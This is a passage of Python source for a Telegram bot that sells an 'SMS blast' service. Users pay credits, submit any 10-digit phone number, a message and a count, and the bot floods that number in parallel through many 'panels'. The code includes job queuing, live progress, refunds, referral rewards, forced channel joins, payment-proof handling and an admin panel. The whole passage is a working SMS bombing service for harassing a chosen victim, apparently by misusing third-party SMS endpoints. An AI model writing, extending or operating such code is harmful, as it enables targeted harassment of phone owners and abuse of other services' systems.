    await x("INSERT INTO settings(k,v) VALUES(?,?) ON CONFLICT(k) DO UPDATE SET v=excluded.v",(k,v))

async def get_user(uid):
    u = await q1("SELECT * FROM users WHERE id=?", (uid,))
    if not u:
        await x("INSERT OR IGNORE INTO users(id) VALUES(?)",(uid,))
        u = await q1("SELECT * FROM users WHERE id=?",(uid,))
    return u

async def add_credits(uid,n):
    await x("UPDATE users SET credits=MAX(0,credits+?) WHERE id=?",(n,uid))

async def log_admin(a, act, d=""):
    await x("INSERT INTO logs(admin,action,detail) VALUES(?,?,?)",(a,act,d))

async def sync_panels():
    await DB.executemany("INSERT OR IGNORE INTO panels(name,url,key) VALUES(?,?,?)", PANELS)
    await DB.commit()
    PANEL_BY_NAME.clear()
    for r in await q("SELECT name,url,key FROM panels WHERE active=1"):
        PANEL_BY_NAME[r["name"]] = (r["url"], r["key"])

# ============================= JOBS =================================
@dataclass
class Job:
    id: str
    uid: int
    phone: str
    text: str
    chat: int
    want: int = 0                    # user-chosen message count
    cancel: asyncio.Event = field(default_factory=asyncio.Event)
    stage: str = "queue"
    total: int = 0
    sent: int = 0
    fail: int = 0
    panels_done: int = 0
    panels_total: int = 0
    cost: int = 0
    started: float = 0.0
    status_msg: Message | None = None
    ticker: list = field(default_factory=list)

JOBS: dict[str, Job] = {}
USER_JOB: dict[int, str] = {}
QUEUE: asyncio.Queue[Job] = asyncio.Queue()

def jid(): return "".join(random.choices(string.ascii_uppercase + string.digits, k=6))

class Anim:
    """live animated progress renderer"""
    def __init__(self, job: Job):
        self.job = job
        self.stop = False
        self.i = 0

    def render(self) -> str:
        j = self.job; i = self.i
        if j.stage == "queue":
            return (f"{SPIN[i%len(SPIN)]} <b>QUEUE ME HO</b>\n{hb(i)}\n"
                    f"{e('clock')} Position: <b>{list(JOBS).index(j.id)+1}</b>\n"
                    f"{e('sms')} Target: <b>{j.want}</b> SMS\n"
                    f"{e('users')} Running: <b>{sum(1 for x_ in JOBS.values() if x_.stage=='run')}</b>/{WORKERS}\n"
                    f"{e('info')} Queue me wait karo...")
        if j.stage == "scan":
            return (f"{ORBIT[i%len(ORBIT)]} <b>PANELS SCAN HO RAHE HAIN</b>\n{hb(i)}\n"
                    f"{e('panel')} Loaded: <b>{len(PANEL_BY_NAME)}</b>\n"
                    f"{e('sms')} Target: <b>{j.want}</b> SMS\n"
                    f"{PULSE[i%len(PULSE)]} live clients dhoondhe ja rahe hain...")
        if j.stage in ("run","cancel"):
            el = time.time() - j.started
            done = j.sent + j.fail
            pct = (done / j.want * 100) if j.want else 0
            eta = (el / pct * (100-pct)) if pct > 0 else 0
            head = f"{e('skull')} <b>CANCELLING</b>" if j.stage=="cancel" else \
                   f"{ROCKET[i%len(ROCKET)]} <b>BLASTING</b> {spark(i)}"
            tail = "\n".join(j.ticker[-6:]) or "…"
            return (f"{head}\n{hb(i)}\n"
                    f"{bar(pct, 12, i)} <b>{pct:.0f}%</b>\n"
                    f"{e('sms')} Sent <b>{j.sent}</b>/{j.want}  {e('cross')} Fail <b>{j.fail}</b>\n"
                    f"{e('panel')} Panels <b>{j.panels_done}</b>/{j.panels_total}\n"
                    f"{e('clock')} {fmt_t(el)}  ETA {fmt_t(eta)}\n"
                    f"{e('fire')} Speed <b>{j.sent/max(el,.5):.0f}</b>/s\n"
                    f"┈┈┈┈┈┈┈┈┈┈┈┈┈┈┈┈┈┈┈┈\n{tail}")
        return "…"

    def kb(self):
        return InlineKeyboardMarkup(inline_keyboard=[[
            btn("STOP", cb=f"stop:{self.job.id}", style="danger", icon="stop")]])

    async def run(self):
        while not self.stop:
            try:
                if self.job.status_msg:
                    await self.job.status_msg.edit_text(self.render(), reply_markup=self.kb())
            except TelegramRetryAfter as ex:
                await asyncio.sleep(ex.retry_after)
            except TelegramBadRequest as ex:
                if "DOCUMENT_INVALID" in str(ex) or "ENTITY_TEXT_INVALID" in str(ex):
                    globals()["EMOJI_OFF"] = True
            except Exception:
                pass
            self.i += 1
            await asyncio.sleep(EDIT_EVERY)

async def run_job(bot: Bot, job: Job):
    anim = Anim(job)
    atask = asyncio.create_task(anim.run())
    jsem = asyncio.Semaphore(PER_JOB_SEM)
    try:
        job.stage = "scan"
        names = list(PANEL_BY_NAME)
        plan = {}
        ssem = asyncio.Semaphore(60)
        async def scan(n):
            async with ssem:
                plan[n] = await ENG.discover(n)
        await asyncio.gather(*(scan(n) for n in names))
        live = {k:v for k,v in plan.items() if v[1]}

        if not live or job.cancel.is_set():
            job.stage = "done"
            anim.stop = True; await atask
            await safe_edit(job.status_msg,
                f"{e('cross')} <b>Koi live client nahi mila</b>" if not live else f"{e('cross')} Cancelled",
                back_kb())
            await add_credits(job.uid, job.cost)
            return

        # ---- build the exact target list, round-robin across panels ----
        queues: dict[str, list] = {n: [] for n in live}
        cur = {n: 0 for n in live}
        active = list(live)
        picked = 0
        while picked < job.want and active:
            for n in list(active):
                path, ids = live[n]
                if cur[n] >= len(ids):
                    active.remove(n)
                    continue
                queues[n].append((path, ids[cur[n]]))
                cur[n] += 1
                picked += 1
                if picked >= job.want:
                    break

        queues = {n: q_ for n, q_ in queues.items() if q_}
        if not queues:
            job.stage = "done"
            anim.stop = True; await atask
            await safe_edit(job.status_msg, f"{e('cross')} <b>Target nahi bana</b>", back_kb())
            return

        job.want = sum(len(v) for v in queues.values())   # clamp to what exists
        job.panels_total = len(queues)
        job.cost = cost_of(job.want)

        u = await get_user(job.uid)
        if u["credits"] < job.cost:
            job.stage = "done"; anim.stop = True; await atask
            await safe_edit(job.status_msg,
                f"{e('warn')} Credits kam.\nChahiye <b>{job.cost}</b>, hai <b>{u['credits']}</b>",
                back_kb())
            return
        await x("UPDATE users SET credits=credits-? WHERE id=?", (job.cost, job.uid))

        job.stage = "run"; job.started = time.time()
        reserved = 0
        panel_list = list(queues)

        def claim(n) -> list:
            """Sync reservation so parallel tasks never overshoot job.want."""
            nonlocal reserved
            budget = job.want - reserved
            if budget <= 0:
                return []
            take = queues[n][:min(CHUNK, budget)]
            del queues[n][:len(take)]
            reserved += len(take)
            return take

        async def fire(n):
            take = claim(n)
            if take:
                async with jsem:
                    res = await asyncio.gather(
                        *[asyncio.wait_for(ENG.send(n, p, c, job.phone, job.text), 20)
                          for p, c in take],
                        return_exceptions=True)
                ok = sum(1 for r in res if r is True)
                job.sent += ok; job.fail += len(res) - ok
                buf("UPDATE panels SET ok=ok+?, fail=fail+? WHERE name=?",
                    (ok, len(res) - ok, n))
                job.ticker.append(f"{'🟢' if ok else '🔴'} {n[:22]} +{ok}/{len(res)}")
            if not queues[n]:
                job.panels_done += 1
                if n in panel_list: panel_list.remove(n)

        while panel_list and not job.cancel.is_set() and reserved < job.want:
            await asyncio.gather(*(fire(n) for n in list(panel_list)))

        cancelled = job.cancel.is_set()
        done = job.sent + job.fail
        used = max(1, math.ceil((done / max(job.want, 1)) * job.cost))
        refund = max(0, job.cost - used) if cancelled else 0
        if refund: await add_credits(job.uid, refund)
        if not cancelled:
            buf("UPDATE users SET total_sms=total_sms+?, total_spent=total_spent+?, last_blast=? WHERE id=?",
                (job.sent, job.cost, time.time(), job.uid))
        buf("INSERT INTO history(uid,number,msg,sent,fail,credits) VALUES(?,?,?,?,?,?)",
            (job.uid, job.phone, job.text, job.sent, job.fail, used))

        el = time.time() - job.started
        anim.stop = True; await asyncio.sleep(0.05); await atask
        head = f"{e('skull')} <b>STOPPED</b>" if cancelled else f"{e('ok')} <b>BLAST COMPLETE</b>"
        await safe_edit(job.status_msg,
            f"{head}\n{bar(100 if not cancelled else (done/job.want*100 if job.want else 0),12)}\n"
            f"{e('sms')} Sent <b>{job.sent}</b>/{job.want}\n{e('cross')} Fail <b>{job.fail}</b>\n"
            f"{e('panel')} Panels <b>{job.panels_done}</b>/{job.panels_total}\n"
            f"{e('clock')} {fmt_t(el)}  {e('fire')} {job.sent/max(el,.5):.0f}/s\n"
            f"{e('money')} Cost <b>{used}</b>" + (f" (refund {refund})" if refund else ""),
            back_kb())
    except Exception as ex:
        log.exception("job")
        anim.stop = True
        try: await safe_edit(job.status_msg, f"{e('cross')} Error: <code>{html.escape(str(ex))}</code>")
        except Exception: pass
    finally:
        anim.stop = True
        JOBS.pop(job.id, None)
        if USER_JOB.get(job.uid) == job.id: USER_JOB.pop(job.uid, None)

async def worker(bot: Bot):
    while True:
        job = await QUEUE.get()
        try: await run_job(bot, job)
        except Exception: log.exception("worker")
        finally: QUEUE.task_done()

# ============================ ROUTERS ===============================
router = Router(); admin_router = Router()
BOT_REF: Bot | None = None

class Sms(StatesGroup):
    number = State(); message = State(); count = State(); confirm = State()
class Pay(StatesGroup):
    proof = State()
class Adm(StatesGroup):
    bc = State(); credits = State(); panel_add = State(); panel_del = State()
    force_add = State(); force_del = State(); setv = State(); redeem = State(); find = State()

def is_admin(u): return u in ADMIN_IDS

def back_kb(t="home"):
    return InlineKeyboardMarkup(inline_keyboard=[[
        btn("Back", cb=t, style="primary", icon="back")]])

def menu_kb(uid):
    kb = [
        [btn("START BLAST", cb="send", style="success", icon="rocket")],
        [btn("BUY CREDIT", cb="buy", style="primary", icon="money"),
         btn("REFER & EARN", cb="ref", style="primary", icon="gift")],
        [btn("MY STATS", cb="mystats", style="primary", icon="chart"),
         btn("LIVE LOAD", cb="load", style="primary", icon="globe")],
        [btn("HELP", cb="help", style="primary", icon="info")],
    ]
    if is_admin(uid):
        kb.append([btn("ADMIN PANEL", cb="adm", style="danger", icon="crown")])
    return InlineKeyboardMarkup(inline_keyboard=kb)

def home_text(u):
    return (f"{e('crown')} <b>{BOT_NAME}</b>\n{hb(0)}\n"
            f"{e('users')} <b>{html.escape(u['name'] or 'N/A')}</b>\n"
            f"{e('money')} Credits <b>{u['credits']}</b> → <b>{u['credits']*SMS_PER_CREDIT}</b> SMS\n"
            f"{e('gift')} Referrals <b>{u['ref_count']}</b> · {REFER_REWARD}c each\n"
            f"{e('bolt')} 1c = {SMS_PER_CREDIT} SMS · {MIN_SMS}-{MAX_SMS} per blast\n\nKuch chuno 👇")

async def need_join(bot, uid):
    rows = await q("SELECT chat_id,title,invite FROM force")
    miss = []
    for r in rows:
        try:
            m = await bot.get_chat_member(r["chat_id"], uid)
            if m.status in (ChatMemberStatus.LEFT, ChatMemberStatus.KICKED): miss.append(r)
        except Exception: pass
    return miss

# ===================== FORCE JOIN — helpers =========================
_join_cache: dict[int, tuple[float, list]] = {}
JOIN_TTL = 60

def _fwd_chat(msg: Message):
    """Forwarded channel/group se (chat_id, title) nikaalo, warna None."""
    fo = getattr(msg, "forward_origin", None)
    if fo is not None:
        chat = getattr(fo, "chat", None) or getattr(fo, "sender_chat", None)
        if chat is not None:
            title = getattr(chat, "title", None) or getattr(fo, "sender_user_name", None) or str(chat.id)
            return chat.id, title
        return None
    c = getattr(msg, "forward_from_chat", None)
    if c is not None:
        return c.id, (c.title or str(c.id))
    return None

async def _resolve_invite(bot: Bot, chat_id: int):
    """Public username -> invite; warna fresh invite link; warna primary link."""
    chat = None
    try:
        chat = await bot.get_chat(chat_id)
    except Exception:
        pass
    if chat is not None and getattr(chat, "username", None):
        return f"https://t.me/{chat.username}"
    try:
        lk = await bot.create_chat_invite_link(chat_id, name="force")
        if lk and lk.invite_link:
            return lk.invite_link
    except Exception:
        pass
    if chat is not None and getattr(chat, "invite_link", None):
        return chat.invite_link
    return None

def join_text():
    return (f"{e('lock')} <b>Pehle join karo</b>\n{hb(8)}\n"
            f"{e('info')} Neeche join karke <b>JOINED</b> dabao.")

def join_kb(miss):
    kb = [[btn(f"JOIN {m['title'][:28]}", url=m["invite"], style="primary", icon="siren")]
          for m in miss]
    kb.append([btn("JOINED", cb="checkjoin", style="success", icon="ok")])
    return InlineKeyboardMarkup(inline_keyboard=kb)

async def missing_cached(bot, uid):
    hit = _join_cache.get(uid)
    if hit and time.time() - hit[0] < JOIN_TTL:
        return hit[1]
    miss = await need_join(bot, uid)
    _join_cache[uid] = (time.time(), miss)
    return miss

class ForceGuard(BaseMiddleware):
    """Bina force join kiye koi button/command nahi chalega. Admins exempt."""
    async def __call__(self, handler, event, data):
        bot = data.get("bot")
        user = data.get("event_from_user") or getattr(event, "from_user", None)
        if bot is None or user is None or is_admin(user.id):
            return await handler(event, data)
        if isinstance(event, Message) and (event.text or "").lstrip().startswith("/start"):
            return await handler(event, data)
        if isinstance(event, CallbackQuery) and event.data == "checkjoin":
            return await handler(event, data)
        miss = await missing_cached(bot, user.id)
        if not miss:
            return await handler(event, data)
        kb, txt = join_kb(miss), join_text()
        if isinstance(event, CallbackQuery):
            try: await event.answer("🔒 Pehle join karo", show_alert=True)
            except Exception: pass
            try: await safe_edit(event.message, txt, kb)
            except Exception:
                try: await event.message.answer(txt, reply_markup=kb)
                except Exception: pass
            return None
        await safe_answer(event, txt, kb)
        return None

@router.message(CommandStart())
async def start(msg: Message, bot: Bot):
    uid = msg.from_user.id
    args = (msg.text or "").split(maxsplit=1)
    ref = int(args[1]) if len(args)>1 and args[1].isdigit() else 0
    u = await get_user(uid)
    await x("UPDATE users SET name=?, username=? WHERE id=?",
            (msg.from_user.full_name, msg.from_user.username or "", uid))
    if not u["joined"]:
        if ref and ref != uid and await q1("SELECT id FROM users WHERE id=?",(ref,)):
            await x("UPDATE users SET ref_by=?, ref_count=ref_count+1, credits=credits+? WHERE id=?",
                    (ref, REFER_REWARD, ref))
            await add_credits(uid, FREE_TRIAL)
            try: await bot.send_message(ref, f"{e('gift')} <b>+{REFER_REWARD} credits</b> · <code>{uid}</code> ne join kiya")
            except Exception: pass
        else:
            await add_credits(uid, FREE_TRIAL)
        await x("UPDATE users SET joined=1 WHERE id=?",(uid,))
    if u["banned"]:
        await safe_answer(msg, f"{e('cross')} Banned. {SUPPORT}"); return
    miss = await need_join(bot, uid)
    if miss:
        _join_cache[uid] = (time.time(), miss)
        await safe_answer(msg, join_text(), join_kb(miss))
        return
    # animated welcome
    m = await msg.answer(f"{ORBIT[0]} <b>Welcome</b>")
    for i in range(1, 4):
        await asyncio.sleep(0.25)
        try: await m.edit_text(f"{ORBIT[i]} <b>Welcome</b>")
        except Exception: pass
    await safe_edit(m, home_text(await get_user(uid)), menu_kb(uid))

@router.message(Command("cancel"))
async def u_cancel(msg: Message, state: FSMContext):
    """Wipe any pending FSM state. Registered early so it wins over text steps."""
    await state.clear()
    await safe_answer(msg, f"{e('cross')} <b>Cancelled</b>", menu_kb(msg.from_user.id))

@router.callback_query(F.data=="checkjoin")
async def cb_cj(cb: CallbackQuery, bot: Bot):
    _join_cache.pop(cb.from_user.id, None)
    if await need_join(bot, cb.from_user.id):
        await cb.answer("❌ Baaki hai", show_alert=True); return
    await safe_edit(cb.message, home_text(await get_user(cb.from_user.id)), menu_kb(cb.from_user.id))
    await cb.answer("✅")

@router.callback_query(F.data=="home")
async def cb_home(cb: CallbackQuery, state: FSMContext):
    await state.clear()
    await safe_edit(cb.message, home_text(await get_user(cb.from_user.id)), menu_kb(cb.from_user.id))
    await cb.answer()

@router.callback_query(F.data=="help")
async def cb_help(cb: CallbackQuery):
    await safe_edit(cb.message,
        f"{e('info')} <b>HELP</b>\n{hb(3)}\n"
        f"1️⃣ Credits lo\n2️⃣ START BLAST → number → message → kitne SMS\n"
        f"3️⃣ Bot {len(PANEL_BY_NAME)} panels pe parallel blast karega\n\n"
        f"{e('sms')} Min <b>{MIN_SMS}</b> · Max <b>{MAX_SMS}</b> SMS per blast\n"
        f"{e('money')} 1 credit = {SMS_PER_CREDIT} SMS\n{e('gift')} Refer = {REFER_REWARD}c\n"
        f"{e('clock')} Cooldown {COOLDOWN}s\n{e('warn')} DND numbers pe SMS na aaye to normal\n"
        f"{e('siren')} Support {SUPPORT}", back_kb())
    await cb.answer()

@router.callback_query(F.data=="load")
async def cb_load(cb: CallbackQuery):
    run = [j for j in JOBS.values() if j.stage=="run"]
    txt = (f"{e('chart')} <b>LIVE LOAD</b>\n{hb(5)}\n"
           f"{e('users')} Running jobs <b>{len(run)}</b>/{WORKERS}\n"
           f"{e('clock')} Queued <b>{QUEUE.qsize()}</b>\n")
    for j in run[:6]:
        txt += f"\n{e('rocket')} <code>{j.id}</code> {j.sent}/{j.want} · {j.panels_done}/{j.panels_total}"
    await safe_edit(cb.message, txt, back_kb())
    await cb.answer()

@router.callback_query(F.data=="mystats")
async def cb_ms(cb: CallbackQuery):
    u = await get_user(cb.from_user.id)
    await safe_edit(cb.message,
        f"{e('chart')} <b>MY STATS</b>\n{hb(7)}\n"
        f"{e('money')} Credits <b>{u['credits']}</b>\n{e('sms')} SMS <b>{u['total_sms']}</b>\n"
        f"{e('fire')} Spent <b>{u['total_spent']}</b>\n{e('users')} Refs <b>{u['ref_count']}</b>",
        back_kb())
    await cb.answer()

@router.callback_query(F.data=="ref")
async def cb_ref(cb: CallbackQuery, bot: Bot):
    me = await bot.get_me(); u = await get_user(cb.from_user.id)
    await safe_edit(cb.message,
        f"{e('gift')} <b>REFER & EARN</b>\n{hb(9)}\n"
        f"Har join pe <b>{REFER_REWARD} credits</b>\n\n{e('users')} Count <b>{u['ref_count']}</b>\n\n"
        f"{e('bolt')} <code>https://t.me/{me.username}?start={cb.from_user.id}</code>",
        back_kb())
    await cb.answer()

@router.callback_query(F.data=="buy")
async def cb_buy(cb: CallbackQuery):
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [btn("PAYMENT DONE", cb="paid", style="success", icon="ok")],
        [btn("Back", cb="home", style="primary", icon="back")]])
    await safe_edit(cb.message, await setting("payment", DEFAULT_PAYMENT), kb)
    await cb.answer()

# ------------------------ PAYMENT PROOF FLOW ------------------------
@router.callback_query(F.data=="paid")
async def cb_paid(cb: CallbackQuery, state: FSMContext):
    """Opens the proof collector instead of just pinging admins."""
    await state.set_state(Pay.proof)
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [btn("Cancel", cb="home", style="danger", icon="cross")]])
    await safe_edit(cb.message,
        f"{e('money')} <b>PAYMENT PROOF</b>\n{hb(2)}\n\n"
        f"{e('page')} Screenshot bhejo (photo ya PDF)\n"
        f"{e('info')} Sath me <b>UTR / Transaction ID</b> likho — caption me ya alag message me.\n\n"
        f"{e('clock')} Admin verify karke credit dega. /cancel se bahar nikal sakte ho.",
        kb)
    await cb.answer()

@router.message(Pay.proof, Command("cancel"))
async def pay_cancel(msg: Message, state: FSMContext):
    await state.clear()
    await safe_answer(msg, f"{e('cross')} Cancelled", menu_kb(msg.from_user.id))

@router.message(Pay.proof)
async def pay_proof(msg: Message, state: FSMContext, bot: Bot):
    """Any content in Pay.proof = a proof. Copy it straight to every admin."""
    await state.clear()
    u = await get_user(msg.from_user.id)
    raw = (msg.text or msg.caption or "").strip()
    m = UTR_RE.search(raw)
    utr = m.group(0) if m else "-"

    head = (f"{e('money')} <b>NEW PAYMENT PROOF</b>\n{hb(6)}\n"
            f"{e('users')} {html.escape(msg.from_user.full_name)}\n"
            f"{e('info')} <code>{msg.from_user.id}</code> @{msg.from_user.username or '-'}\n"
            f"{e('money')} Balance <b>{u['credits']}</b>c\n"
            f"{e('page')} UTR <code>{html.escape(utr)}</code>")
    kb = InlineKeyboardMarkup(inline_keyboard=[[
        btn(f"GIVE {msg.from_user.id}", cb=f"pg:{msg.from_user.id}",
            style="success", icon="plus")]])

    sent = 0
    for a in ADMIN_IDS:
        try:
            await bot.send_message(a, head, reply_markup=kb)
            await msg.copy_to(a)          # real photo / pdf / text goes along
            sent += 1
        except Exception:
            log.exception("pay notify -> %s", a)

    await log_admin(msg.from_user.id, "payment_proof", f"utr={utr} admins={sent}")

    if sent:
        await safe_answer(msg,
            f"{e('ok')} <b>Proof admin ko bhej diya</b>\n"
            f"{e('page')} UTR <code>{html.escape(utr)}</code>\n"
            f"{e('clock')} Verify hone ke baad credit mil jayega.",
            menu_kb(msg.from_user.id))
    else:
        await safe_answer(msg,
            f"{e('warn')} Admin tak deliver nahi hua. {SUPPORT} pe screenshot bhejo.",
            menu_kb(msg.from_user.id))

# -------------------------- SEND FLOW -------------------------------
@router.callback_query(F.data=="send")
async def cb_send(cb: CallbackQuery, state: FSMContext):
    u = await get_user(cb.from_user.id)
    if u["credits"] < 1:
        await cb.answer(f"❌ Min {MIN_SMS} SMS = 1 credit chahiye", show_alert=True); return
    if USER_JOB.get(cb.from_user.id):
        await cb.answer("⏳ Tera ek blast already chal raha hai", show_alert=True); return
    if time.time() - u["last_blast"] < COOLDOWN:
        await cb.answer(f"⏳ {int(COOLDOWN-(time.time()-u['last_blast']))}s baad", show_alert=True); return
    await state.set_state(Sms.number)
    await safe_edit(cb.message, f"{e('sms')} <b>10 digit number bhejo</b>", back_kb())
    await cb.answer()

@router.message(Sms.number, F.text)
async def s_num(msg: Message, state: FSMContext):
    d = "".join(c for c in msg.text if c.isdigit())
    if len(d) < 10:
        await safe_answer(msg, f"{e('cross')} 10 digit chahiye"); return
    await state.update_data(number=d[-10:]); await state.set_state(Sms.message)
    await safe_answer(msg, f"{e('sms')} <b>Message likho</b> (default: Hello)")

@router.message(Sms.message, F.text)
async def s_msg(msg: Message, state: FSMContext):
    await state.update_data(message=msg.text[:300] or "Hello")
    await state.set_state(Sms.count)
    await safe_answer(msg,
        f"{e('dice')} <b>Kitne SMS bhejne hain?</b>\n{hb(11)}\n"
        f"Min <b>{MIN_SMS}</b> · Max <b>{MAX_SMS}</b>\n"
        f"{e('money')} 1 credit = {SMS_PER_CREDIT} SMS")

@router.message(Sms.count, F.text)
async def s_count(msg: Message, state: FSMContext):
    digits = "".join(c for c in msg.text if c.isdigit())
    if not digits:
        await safe_answer(msg, f"{e('cross')} Sirf number bhejo ({MIN_SMS}-{MAX_SMS})"); return
    n = int(digits)
    if n < MIN_SMS or n > MAX_SMS:
        await safe_answer(msg, f"{e('warn')} {MIN_SMS} se {MAX_SMS} ke beech chuno"); return
    await state.update_data(count=n)
    await state.set_state(Sms.confirm)          # <-- THE FIX: state must match cb_go
    d = await state.get_data()
    u = await get_user(msg.from_user.id)
    cost = cost_of(n)
    warn = "" if u["credits"] >= cost else f"\n{e('warn')} Credits kam! Chahiye <b>{cost}</b>, hai <b>{u['credits']}</b>"
    kb = InlineKeyboardMarkup(inline_keyboard=[
        [btn("BLAST NOW", cb="go", style="success", icon="fire")],
        [btn("Cancel", cb="home", style="danger", icon="cross")]])
    await safe_answer(msg, f"{e('info')} <b>CONFIRM</b>\n{hb(11)}\n"
                     f"{e('sms')} Number <code>{d.get('number','')}</code>\n"
                     f"{e('page')} Msg {html.escape(d.get('message',''))}\n"
                     f"{e('rocket')} Qty <b>{n}</b> SMS\n"
                     f"{e('money')} Cost <b>{cost}</b> credit{warn}", kb)

@router.callback_query(F.data=="go", Sms.confirm)
async def cb_go(cb: CallbackQuery, state: FSMContext, bot: Bot):
    d = await state.get_data(); await state.clear()
    uid = cb.from_user.id
    if USER_JOB.get(uid):
        await cb.answer("⏳ Already running", show_alert=True); return
    if not d.get("number") or not d.get("count"):
        await cb.answer("❌ Data gaya, dobara bhej", show_alert=True); return

    u = await get_user(uid)
    cost = cost_of(int(d["count"]))
    if u["credits"] < cost:
        await cb.answer(f"❌ Chahiye {cost} credit, hai {u['credits']}", show_alert=True); return

    job = Job(id=jid(), uid=uid, phone=d["number"],
              text=d.get("message") or "Hello", chat=cb.message.chat.id,
              want=int(d["count"]))
    job.status_msg = await bot.send_message(uid, f"{SPIN[0]} <b>QUEUE...</b>")
    JOBS[job.id] = job; USER_JOB[uid] = job.id
    await QUEUE.put(job)
    await safe_edit(cb.message, f"{e('ok')} Queued as <code>{job.id}</code>\n"
                               f"{e('sms')} Qty <b>{job.want}</b>\n"
                               f"{e('users')} Position {QUEUE.qsize()}", back_kb())
    await cb.answer("🚀")

@router.callback_query(F.data=="go")
async def cb_go_stale(cb: CallbackQuery):
    """Catches BLAST NOW pressed after the FSM state is gone (old messages)."""
    await cb.answer("⚠️ Purana button hai — START BLAST se dobara banao", show_alert=True)

@router.callback_query(F.data.startswith("stop:"))
async def cb_stop(cb: CallbackQuery):
    job = JOBS.get(cb.data.split(":")[1])
    if not job: await cb.answer("Khatam ho gaya", show_alert=True); return
    if cb.from_user.id != job.uid and not is_admin(cb.from_user.id):
        await cb.answer("❌", show_alert=True); return
    job.cancel.set(); job.stage = "cancel"
    await cb.answer("🛑 Stopping...", show_alert=True)

# ============================ ADMIN =================================
def adm_kb():
    return InlineKeyboardMarkup(inline_keyboard=[
        [btn("Dashboard", cb="a:dash", style="primary", icon="chart"),
         btn("Jobs", cb="a:jobs", style="primary", icon="rocket")],
        [btn("Broadcast", cb="a:bc", style="primary", icon="siren"),
         btn("Redeem Gen", cb="a:redeem", style="primary", icon="dice")],
        [btn("Give", cb="a:give", style="success", icon="plus"),
         btn("Take", cb="a:take", style="danger", icon="minus")],
        [btn("Find", cb="a:find", style="primary", icon="search"),
         btn("Users", cb="a:users", style="primary", icon="users")],
        [btn("Ban", cb="a:ban", style="danger", icon="ban"),
         btn("Unban", cb="a:unban", style="success", icon="ok")],
        [btn("Panels", cb="a:panels", style="primary", icon="panel"),
         btn("Check", cb="a:check", style="primary", icon="scan")],
        [btn("Force Join", cb="a:force", style="primary", icon="lock"),
         btn("Settings", cb="a:set", style="primary", icon="gear")],
        [btn("Logs", cb="a:logs", style="primary", icon="page"),
         btn("Export", cb="a:export", style="success", icon="export")],
        [btn("Home", cb="home", style="primary", icon="back")]])

@admin_router.callback_query(F.data=="adm")
async def a_home(cb: CallbackQuery):
    if not is_admin(cb.from_user.id):
        await cb.answer("❌", show_alert=True); return
    await safe_edit(cb.message, f"{e('crown')} <b>ADMIN PANEL</b>\n{hb(0)}", adm_kb())
    await cb.answer()

@admin_router.callback_query(F.data=="a:dash")
async def a_dash(cb: CallbackQuery):
    msg = cb.message
    try: await cb.answer()
    except Exception: pass
    for i in range(10):
        tot = (await q1("SELECT COUNT(*) c FROM users"))["c"]
        act = (await q1("SELECT COUNT(*) c FROM users WHERE last_blast>?",(time.time()-86400,)))["c"]
        cr = (await q1("SELECT COALESCE(SUM(credits),0) c FROM users"))["c"]
        sms = (await q1("SELECT COALESCE(SUM(total_sms),0) c FROM users"))["c"]
        pn = (await q1("SELECT COUNT(*) c FROM panels WHERE active=1"))["c"]
        run = sum(1 for j in JOBS.values() if j.stage=="run")
        try:
            await safe_edit(msg,
                f"{ORBIT[i%len(ORBIT)]} <b>LIVE DASHBOARD</b>\n{hb(i)}\n"
                f"{e('users')} Users <b>{tot}</b> · 24h <b>{act}</b>\n"
                f"{e('money')} Credits <b>{cr}</b> · SMS <b>{sms}</b>\n"
                f"{e('panel')} Panels <b>{pn}</b> · Jobs <b>{run}</b>/{WORKERS}\n"
                f"{e('clock')} Queue <b>{QUEUE.qsize()}</b> · {PULSE[i%len(PULSE)]}",
                InlineKeyboardMarkup(inline_keyboard=[
                    [btn("Refresh", cb="a:dash", style="primary", icon="scan")],
                    [btn("Back", cb="adm", style="primary", icon="back")]]))
        except Exception: pass
        await asyncio.sleep(2)

@admin_router.callback_query(F.data=="a:jobs")
async def a_jobs(cb: CallbackQuery):
    if not JOBS:
        await safe_edit(cb.message, f"{e('info')} Koi active job nahi", back_kb("adm"))
        await cb.answer(); return
    kb, txt = [], f"{e('rocket')} <b>ACTIVE JOBS</b>\n{hb(4)}\n"
    for j in list(JOBS.values())[:10]:
        txt += f"\n{e('sms')} <code>{j.id}</code> u:{j.uid} {j.stage} {j.sent}/{j.want}"
        kb.append([btn(f"STOP {j.id}", cb=f"stop:{j.id}", style="danger", icon="stop")])
    kb.append([btn("Back", cb="adm", style="primary", icon="back")])
    await safe_edit(cb.message, txt, InlineKeyboardMarkup(inline_keyboard=kb))
    await cb.answer()

@admin_router.callback_query(F.data=="a:bc")
async def a_bc(cb: CallbackQuery, state: FSMContext):
    await state.set_state(Adm.bc)
    await safe_edit(cb.message, f"{e('siren')} <b>Broadcast bhejo</b>")
    await cb.answer()

@admin_router.message(Adm.bc)
async def a_bc_do(msg: Message, state: FSMContext):
    await state.clear()
    us = await q("SELECT id FROM users WHERE banned=0")
    await msg.answer(f"{e('clock')} {len(us)} users...")
    ok = bad = 0
    for r in us:
        try: await msg.copy_to(r["id"]); ok += 1
        except Exception: bad += 1
        await asyncio.sleep(0.035)
    await msg.answer(f"{e('ok')} OK {ok} · {e('cross')} Fail {bad}")
    await log_admin(msg.from_user.id, "broadcast", f"{ok}/{bad}")

async def _cred(cb, state, sign, uid=None):
    await state.set_state(Adm.credits)
    await state.update_data(sign=sign, uid=uid)
    fmt = f"Amount bhejo (<code>{uid}</code>)" if uid else "Format: <code>id amount</code>"
    await safe_edit(cb.message, f"{e('plus') if sign>0 else e('minus')} {fmt}")
    await cb.answer()

@admin_router.callback_query(F.data=="a:give")
async def a_give(cb: CallbackQuery, state: FSMContext): await _cred(cb, state, 1)

@admin_router.callback_query(F.data=="a:take")
async def a_take(cb: CallbackQuery, state: FSMContext): await _cred(cb, state, -1)

@admin_router.callback_query(F.data.startswith("pg:"))
async def a_pay_give(cb: CallbackQuery, state: FSMContext):
    """One-tap credit form from a payment proof message."""
    if not is_admin(cb.from_user.id):
        await cb.answer("❌", show_alert=True); return
    try: uid = int(cb.data.split(":")[1])
    except Exception: await cb.answer("❌", show_alert=True); return
    await _cred(cb, state, 1, uid)

@admin_router.message(Adm.credits, F.text)
async def a_cred_do(msg: Message, state: FSMContext, bot: Bot):
    d = await state.get_data()
    pre = d.get("uid")
    parts = msg.text.split()
    try:
        if pre and len(parts) == 1:
            uid, amt = int(pre), int(parts[0])
        else:
            uid, amt = map(int, parts[:2])
    except Exception:
        await safe_answer(msg, f"{e('cross')} {'amount' if pre else 'id amount'}"); return
    await state.clear(); amt *= d["sign"]
    await add_credits(uid, amt)
